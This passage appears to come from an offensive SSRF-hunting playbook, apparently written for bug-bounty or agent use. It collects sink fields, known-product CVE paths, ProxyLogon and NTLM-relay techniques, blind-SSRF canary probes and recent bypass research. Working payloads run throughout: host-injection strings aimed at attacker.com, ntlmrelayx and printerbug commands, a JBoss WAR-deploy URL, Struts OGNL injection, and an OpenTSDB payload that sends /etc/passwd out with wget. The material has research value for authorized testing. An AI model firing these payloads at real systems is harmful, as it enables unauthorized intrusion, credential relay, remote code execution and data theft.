- Try `http://169.254.169.254./`, `http://metadata.google.internal./computeMetadata/v1/`,
  `http://<denied-domain>./`. Combine with case variation and the encodings above.

### 5. Non-obvious sink fields (the parameter isn't named `url`)
SSRF repeatedly hides in config/integration fields that don't look like URLs. Paid/triaged sinks:
- **Mail-server host fields** — Nextcloud Mail `smtpHost` / `imapHost` / `sieveHost` each gave blind
  SSRF + internal port scan. [reports/1746582, 1736390, 1741525]
- **Push / webhook fields** — push-registration `proxyServer` [reports/3623149]; Web-Push
  `endpoint` stored unvalidated then POSTed to [reports/3608558]; export `webhookUrl` (Stripo)
  [reports/2932960].
- **GraphQL argument** — `allTicks(source: …)` performed arbitrary server-side GET.
  [reports/1864188] ($3,000)
- **OIDC/OAuth metadata fetch** — Keycloak `request_uri` (CVE-2020-10770) forces the server to fetch
  an unverified URL during the auth flow. [reports/1379080]

Add to parameter discovery lists: `smtpHost`, `imapHost`, `sieveHost`, `proxyServer`, `endpoint`,
`webhookUrl`, `request_uri`, `masterUrl`, and any GraphQL `source`/`url` argument.

### 6. Known-product SSRF to fingerprint *before* manual hunting
When recon identifies these, fire the known SSRF path first:
| Product | CVE / path | Note |
|---|---|---|
| MS Exchange OWA | CVE-2021-26855 (ProxyLogon) — `Cookie: X-AnonResource-Backend=…` / `X-BEResource` to `/owa/`; CVE-2022-41040 (ProxyNotShell autodiscover) | pre-auth SSRF, routinely chains to RCE [reports/1119228, 1719719] |
| Apache httpd mod_proxy | CVE-2021-40438 — `?unix:…` / malformed `ProxyPassMatch` | GET SSRF to arbitrary backend [reports/1370731] |
| Apache Solr | CVE-2021-27905 — replication `masterUrl` / `shards` param | full-read SSRF [reports/1183472] |
| WordPress | `xmlrpc.php` `pingback.ping` | unauth blind SSRF / internal port scan [reports/1890719] |

---

## Techniques From Researcher Blogs

Generalizable primitives distilled from Orange Tsai's MS Exchange series (ProxyLogon,
ProxyRelay), the Assetnote *blind-ssrf-chains* cheatsheet, and PortSwigger's SSRF academy.
These do **not** repeat the parser-confusion / encoded-IP / gopher material above.

### A. Reverse-proxy backend-URL construction = pre-auth full-read SSRF (Orange Tsai, ProxyLogon CVE-2021-26855)
A front-end proxy that computes its **upstream target from a client-controlled value**
(cookie, header, or path segment) and assembles it with a lenient URL builder is a full-read
SSRF — you control host *and* port, and the proxy frequently attaches its own privileged auth
(Kerberos/NTLM) to the forwarded request, so you hit protected internal services as the
service account.
- Exchange CAS built the backend URL from the cookie `X-AnonResource-Backend`, then
  `UriBuilder` set only `.Host` without validating it. Enclosing the whole URL in
  `[]`/`@`/`#` + an extra `:port` lands on an arbitrary host:port while the builder believes
  the host is fixed: `https://[foo]@attacker.com:443/path#]:444/owa/auth/x.js`
- **Generalize:** wherever a gateway/proxy picks its upstream from request data, host-inject
  with `@`, `#`, `[]`, and a trailing `:port`. Recon signals: a distinct front-end vs
  back-end port (Exchange 80/443 vs 81/444), a `*-Backend` / `*-Target` cookie or header,
  a response proving one request was processed in two contexts.
- **Header-inconsistency corollary (SSRF → auth bypass):** headers the proxy blocks on the
  external path may be *trusted* by the internal context it forwards to. Exchange's
  static-resource route did not strip `msExchLogonMailbox` / `X-CommonAccessToken`, so they
  reached the ECP backend → SYSTEM impersonation. After proxy-SSRF reaches an internal
  service, replay that service's *internal* identity/auth headers — the front-end deny-list
  ≠ the back-end trust-list. Fingerprint first: ProxyLogon (`X-AnonResource-Backend` cookie →
  `/owa/`,`/ecp/`), ProxyShell/ProxyNotShell autodiscover path-confusion
  (`/autodiscover/autodiscover.json?@evil.com/...`). [blog.orange.tw — ProxyLogon part 1]

### B. SSRF / coercion → NTLM relay (Orange Tsai ProxyRelay; CVE-2018-8581, CVE-2021-33768 / -21979)
On Windows/AD targets a "boring" blind SSRF or an outbound-auth-coercion primitive becomes
critical by **relaying the server's own NTLM authentication** to a second internal service,
impersonating its machine account.
- Make the server authenticate outbound to you — SSRF to `\\<OOB>\x` / `http://<OOB>` that
  triggers NTLM, or coerce it (`printerbug.py EX01 ATTACKER`, PetitPotam) — then catch and
  relay: `ntlmrelayx.py -smb2support -t https://INTERNAL/EWS/Exchange.asmx` (switch `:443`→`:444`
  to hit the backend directly).
- **Cross-machine relay beats same-host hardening:** relay EX01's auth to EX02 (not back to
  EX01) to sidestep same-host/EPA checks. Machine accounts often hold privileged rights
  (Exchange `ms-Exch-EPI-Token-Serialization` → impersonate any mailbox; Exchange machine acct
  is local admin of peer Exchange via `Exchange Trusted Subsystem` → relay-to-DCOM
  `MMC20.Application` `ExecuteShellCommand` = RCE).
- Detection: inbound SMB/HTTP NTLM on your `responder` / `ntlmrelayx` listener from the
  target's *machine* account. Kill-switch signal (not exploitable): Extended Protection
  Authentication / channel binding enabled. This is the escalation for the `file://`/UNC
  NetNTLM leak in "Disclosed Paid Reports §3" — don't just crack offline, relay. [blog.orange.tw — ProxyRelay part 4]

### C. SSRF canaries — confirm reach AND fingerprint the service (Assetnote / Frans Rosén)
For blind SSRF, point the sink at a known product's *own* outbound feature; a hit on your
canary both proves internal reach and identifies the software behind the IP. Spray these at
every internal host you discover (§D):

| Product:port | Canary probe |
|---|---|
| Solr :8983 | `/search?q=x&shards=http://CANARY/solr` — SSRF→SSRF bounce; or XXE `q={!xmlparser v='<!DOCTYPE a SYSTEM "http://CANARY/">...'}` |
| WebLogic :7001 | `/uddiexplorer/SearchPublicRegistries.jsp?operator=http://CANARY` (CVE-2014-4210, also CRLF-injectable); CVE-2020-14883 `console.portal` → RCE |
| Druid :8888 | `/status/selfDiscovered/status`, `/druid/coordinator/v1/leader` (200 ⇒ reachable) |
| Struts2 :8080 | append `?redirect:${...ProcessBuilder...new java.net.URL("http://CANARY/")...}` to a known endpoint (S2-016) |
| JBoss :8080 | `/jmx-console/HtmlAdaptor?action=invokeOp&name=jboss.system:service=MainDeployer&methodIndex=17&arg0=http://CANARY/cmd.war` |
| Jira :8080 | `/plugins/servlet/gadgets/makeRequest?url=https://CANARY:443@example.com` (CVE-2019-8451) |
| Jenkins :8080 | `/securityRealm/user/admin/descriptorByName/.../createTokenByPassword?apiUrl=http://CANARY/%23...` (CVE-2018-1000600); Groovy `checkScript` → RCE |
| Hystrix :8080 | `/proxy.stream?origin=http://CANARY/` (CVE-2020-5412) |
| OpenTSDB :4242 | `/q?...yrange=[33:system('wget --post-file /etc/passwd CANARY')]...` (CVE-2020-35476 → RCE) |
| PeopleSoft :443 | POST `/PSIGW/HttpListeningConnector` XXE `<!ENTITY x SYSTEM "http://CANARY">` |

(The product table above already covers Confluence/Jira iconUriServlet CVE-2017-9506 and the
GitLab redis-exporter `scrape?target=`.) [Assetnote — blind-ssrf-chains]

### D. Build the internal target list before spraying (Assetnote)
Blind SSRF is only as good as your host list. Pull DNS datasources for the org: CNAMEs to
`internal-*.<region>.elb.amazonaws.com` and RFC1918 A-records expose in-VPC hosts, and their
names leak the service (`internal-es-livestats-…` ⇒ Elasticsearch :9200). Expand with
`altdns` permutations resolved by `massdns`, then fire the §C canaries at every host — same-VPC
assets are frequently reachable from the SSRF origin. [Assetnote — blind-ssrf-chains]

### E. Side-channel reading of blind responses (Assetnote / PortSwigger)
When the body isn't returned, four signals still leak reachability and sometimes content:
- **Status** — internal `host:port` up `200` vs down `500`/connect-error.
- **Size** — response byte-count differs by whether the target resolved/answered.
- **Timing** — fast reject (connection refused) vs slow (timeout/filtered) = open-port oracle.
- **Error strings** — XXE/parse errors separate *"response returned"* (e.g. `Expected DTD
  markup was not found`) from *"host unreachable"* (`Unable to connect to the remote server`),
  giving a boolean read-oracle for internal content.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### SSRF via HTTP Redirect Loops (2025, #3)
- **What:** novel SSRF technique exploiting how applications follow HTTP redirects — chain redirects in a loop to bypass SSRF protections that only check the initial URL
- **When to use:** target has SSRF protections (allowlist/blocklist) but follows redirects — test whether the protection is applied only on the first request or on each redirect hop
- **Key insight:** many SSRF protections validate only the initial URL, then follow redirects blindly; create a redirect chain: external URL → 302 to `http://169.254.169.254/` — the initial URL passes validation, but the redirect lands on the cloud metadata endpoint. Redirect loops can also exhaust connection pools or bypass rate limits
- URL: https://slcyber.io/assetnote-security-research-center/novel-ssrf-technique-involving-http-redirect-loops/

### NAT Slipstreaming (2020, #5)
- **What:** bypass NAT/firewall restrictions from the browser — force a victim's browser to make requests that trick the NAT into opening inbound ports to the victim's machine
- **When to use:** target is behind a NAT/firewall and you need to reach internal services — combine with SSRF chains or use standalone for direct internal network access
- **Key insight:** exploit ALG (Application Level Gateway) in NATs that inspect SIP/FTP/IRC traffic — craft a web page that sends POST data containing SIP `REGISTER` with the victim's internal IP → the NAT opens a port mapping → attacker can now reach the victim's internal services from the internet. Requires the victim to visit an attacker-controlled page
- URL: https://samy.pl/slipstream/

### 0.0.0.0 Day: exploiting localhost APIs from the browser (2024)
- **What:** bypass browser same-origin protections to access localhost services by targeting `0.0.0.0` instead of `127.0.0.1` or `localhost` — browsers treat `0.0.0.0` differently
- **When to use:** target runs local development servers or desktop apps with HTTP APIs (VS Code, Docker Desktop, AI coding tools, Jupyter) — any localhost service accessible via browser
- **Key insight:** browsers block requests to `127.0.0.1`/`localhost` from external pages (PNA/CORS), but `0.0.0.0` on macOS/Linux routes to localhost yet isn't blocked by Private Network Access checks — `fetch('http://0.0.0.0:8080/api/exec')` from an attacker page reaches local services; combine with CSRF or known API endpoints for RCE
- URL: https://www.oligo.security/blog/0-0-0-0-day-exploiting-localhost-apis-from-the-browser

### Digging for SSRF in Next.js apps (2024)
- **What:** systematic SSRF hunting methodology specific to Next.js — server-side data fetching, API routes, and image optimization are common SSRF sinks
- **When to use:** target uses Next.js — check `getServerSideProps`, `getStaticProps`, API routes, and the built-in image optimization endpoint (`/_next/image?url=`)
- **Key insight:** Next.js `/_next/image?url=` endpoint is a built-in SSRF sink if the `images.remotePatterns` config is permissive; `getServerSideProps` functions that fetch user-controlled URLs are server-side SSRF; and `rewrites` in `next.config.js` that proxy to user-influenced destinations create proxy-based SSRF
- URL: https://www.assetnote.io/resources/research/digging-for-ssrf-in-nextjs-apps

### PostHog SSRF + ClickHouse SQLi + default creds → RCE chain (2025)
- **What:** chain SSRF through PostHog's webhook/plugin system → reach internal ClickHouse → SQLi via escaping 0-day → default PostgreSQL creds → full RCE
- **When to use:** target runs PostHog or a similar analytics platform with webhook/plugin features — any multi-service architecture where SSRF reaches internal databases
- **Key insight:** PostHog's plugin system makes HTTP requests to user-configured URLs (SSRF sink); internal ClickHouse had a SQL escaping 0-day; PostgreSQL used default credentials — chain: external SSRF → internal ClickHouse SQL injection → credential access → PostgreSQL RCE. Demonstrates how "low-impact" SSRF becomes Critical through chaining
- URL: https://mehmetince.net/inside-posthog-how-ssrf-a-clickhouse-sql-escaping-0day-and-default-postgresql-credentials-formed-an-rce-chain-zdi-25-099-zdi-25-097-zdi-25-096/

### URL Validation Bypass Cheat Sheet (2024)
- **What:** PortSwigger's comprehensive cheat sheet for bypassing URL validation — parser differentials, encoding tricks, and edge cases across languages/frameworks
- **When to use:** whenever you need to bypass SSRF URL validation — reference for every known bypass technique
- **Key insight:** URL parsers disagree on: `@` (credentials vs hostname), `\` vs `/`, `#` (fragment), port parsing, IPv6 bracket handling, Unicode normalization, percent-encoding, and null bytes — the cheat sheet catalogs which parsers accept which ambiguous constructs, so you can find the specific bypass for the target's URL validation library
- URL: https://portswigger.net/research/introducing-the-url-validation-bypass-cheat-sheet

### Concealing payloads in URL credentials (2024)
- **What:** hide SSRF payloads in the userinfo component of URLs (`http://payload@allowed-host/`) — many URL parsers extract the hostname differently when credentials are present
- **When to use:** SSRF protection allowlists a specific hostname — try prepending the payload as URL credentials to confuse the hostname extraction
- **Key insight:** `http://evil.com%23@allowed.com/` — some parsers see hostname as `allowed.com` (passing validation), others decode `%23` as `#` and see hostname as `evil.com`; or `http://allowed.com@evil.com/` where the validator checks the first hostname but the HTTP client connects to the second (after `@`)
- URL: https://portswigger.net/research/concealing-payloads-in-url-credentials

### List-Unsubscribe header as SSRF/XSS gadget (2025)
- **What:** abuse the `List-Unsubscribe` email header as an SSRF vector — email platforms that auto-process this header make server-side requests to attacker-controlled URLs
- **When to use:** target processes emails (email platform, newsletter service, CRM) — inject `List-Unsubscribe: <http://attacker.com/ssrf>` in crafted emails
- **Key insight:** RFC 2369 `List-Unsubscribe` tells email clients where to send unsubscribe requests; email platforms that pre-fetch or render these URLs for one-click unsubscribe create a server-side request to the attacker's URL — SSRF from sending an email. Can also inject `javascript:` or `data:` URIs for XSS if the header is rendered in a web UI
- URL: https://security.lauritz-holtmann.de/post/xss-ssrf-list-unsubscribe/

### DNS Rebinding: split-second techniques for Chrome and Safari (2023)
- **What:** reliable DNS rebinding attacks in modern browsers — techniques to achieve rebinding in under 1 second, bypassing browser DNS caching
- **When to use:** target has a web interface accessible from the victim's network (admin panels, IoT devices, development servers) — DNS rebinding accesses them via the victim's browser
- **Key insight:** use multiple A records (one external IP, one internal) with TTL=0 — Chrome picks one randomly per resolution; by racing connections, you get the internal IP within milliseconds. Safari has its own rebinding window via service worker + cache API tricks. Tool: Singularity framework for automated rebinding
- URL: https://www.intruder.io/research/split-second-dns-rebinding-in-chrome-and-safari

### SSRF Cross-Protocol Redirect Bypass (2023)
- **What:** bypass SSRF protections by chaining cross-protocol redirects — HTTP → gopher://, HTTP → file://, HTTP → dict:// via 302 redirects
- **When to use:** target validates the URL scheme (only allows `http/https`) but follows redirects — redirect to a different protocol scheme
- **Key insight:** SSRF protection checks the scheme is `http/https`, but if the HTTP client follows a `302 Location: gopher://127.0.0.1:6379/...` redirect, you bypass the scheme check entirely; test with `Location: file:///etc/passwd`, `Location: gopher://redis:6379/` — many HTTP clients (curl, Python requests) follow cross-protocol redirects by default
- URL: https://blog.doyensec.com/2023/03/16/ssrf-remediation-bypass.html
